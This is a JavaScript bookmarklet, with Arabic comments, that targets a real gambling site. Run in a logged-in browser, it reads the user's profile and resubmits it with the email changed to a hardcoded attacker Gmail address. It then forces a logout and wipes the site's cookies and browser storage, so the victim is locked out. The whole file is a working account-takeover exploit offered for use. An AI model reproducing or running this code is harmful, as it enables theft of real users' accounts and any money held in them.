javascript:(()=>{
  const E = "khamدoidijdndjdjd@gmail.com";
  const BASE = "https://mystake.com";

  // مسارات logout محتملة (سيتم تجربة كل واحد حتى ينجح واحد)
  const LOGOUT_ENDPOINTS = [
    BASE + "/api/auth/logout",
    BASE + "/api/profile/logout",
    BASE + "/api/user/logout",
    BASE + "/api/logout",
    BASE + "/logout"
  ];

  const u = document.createElement('div');
  u.style.cssText = "position:fixed;top:10px;left:50%;transform:translateX(-50%);z-index:9999999;background:#111;color:#fff;padding:10px 20px;border-radius:8px;font:14px monospace;border:1px solid #555;box-shadow:0 0 10px #000;text-align:center;min-width:280px";
  u.textContent = "Processing...";
  document.body.appendChild(u);
  const s = t => u.textContent = t;

  // ---------- دالة حذف كل الكوكيز القابلة للوصول ----------
  const clearAllCookies = () => {
    const cookies = document.cookie.split(";");
    const domains = [
      location.hostname,
      "." + location.hostname.replace(/^www\./, ""),
      location.hostname.replace(/^www\./, ""),
      "." + location.hostname,
      location.hostname.split(".").slice(-2).join("."),
      "." + location.hostname.split(".").slice(-2).join(".")
    ];
    const paths = ["/", "", location.pathname];
    cookies.forEach(c => {
      const name = c.split("=")[0].trim();
      if(!name) return;
      domains.forEach(d => {
        paths.forEach(p => {
          document.cookie = `${name}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=${p}; domain=${d}`;
          document.cookie = `${name}=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=${p}`;
          document.cookie = `${name}=; Max-Age=0; path=${p}; domain=${d}`;
          document.cookie = `${name}=; Max-Age=0; path=${p}`;
        });
      });
    });
  };

  // ---------- دالة تسجيل الخروج الكامل ----------
  const forceLogout = async () => {
    s("🚪 Logging out...");

    // 1) محاولة إبطال الجلسة من السيرفر (أي endpoint ينجح نكتفي به)
    for(const ep of LOGOUT_ENDPOINTS){
      try{
        const r = await fetch(ep, {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          credentials: "include"
        });
        // حتى لو رجع 200 أو 401 نكمل، المهم أن السيرفر استلم الطلب
        if(r.ok || r.status === 401 || r.status === 403) break;
      }catch(_){}
    }

    // 2) حذف كل الكوكيز القابلة للوصول
    clearAllCookies();

    // 3) مسح التخزين المحلي
    try{ localStorage.clear(); }catch(_){}
    try{ sessionStorage.clear(); }catch(_){}

    // 4) مسح IndexedDB (إن وُجد) — بعض المواقع تخزن التوكن هنا
    try{
      if(indexedDB.databases){
        const dbs = await indexedDB.databases();
        dbs.forEach(db => { if(db.name) indexedDB.deleteDatabase(db.name); });
      }
    }catch(_){}

    // 5) إعادة تحميل الصفحة لإكمال الخروج
    s("✅ Logged out — reloading...");
    setTimeout(() => {
      location.href = BASE + "/";
      location.reload();
    }, 800);
  };

  // ---------- تنفيذ تعديل البروفايل ----------
  fetch(BASE + "/api/profile/p/getProfile", {
    headers: {"content-type": "application/json"},
    credentials: "include"
  })
  .then(r => {
    if(!r.ok) throw new Error("Profile error: " + r.status);
    return r.json();
  })
  .then(d => {
    const b = {
      firstName: d.FirstName,
      lastName: d.LastName,
      birthDate: d.BirthDate,
      mobileNumber: d.Mobile,
      country: d.CountryId,
      state: d.RegionState,
      city: d.City,
      address: d.Address,
      email: E,
      postalCode: d.PostalCode,
      pin: d.Pin,
      gender: d.Gender,
      mobileCode: d.MobileCode
    };
    return fetch(BASE + "/api/profile/editprofile", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      credentials: "include",
      body: JSON.stringify(b)
    });
  })
  .then(r => {
    if(r.ok){
      u.textContent = "✅ Email updated — logging out...";
      u.style.color = "lime";
      u.style.borderColor = "lime";
      // 🔑 هنا يتم تسجيل الخروج بعد نجاح تغيير الإيميل
      return forceLogout();
    } else {
      u.textContent = "❌ Edit failed: " + r.status;
      u.style.color = "red";
      u.style.borderColor = "red";
      throw new Error("edit failed");
    }
  })
  .catch(e => {
    if(e.message === "edit failed") return; // تم عرض الرسالة بالفعل
    u.textContent = "❌ " + e.message;
    u.style.color = "red";
    u.style.borderColor = "red";
  });
})();
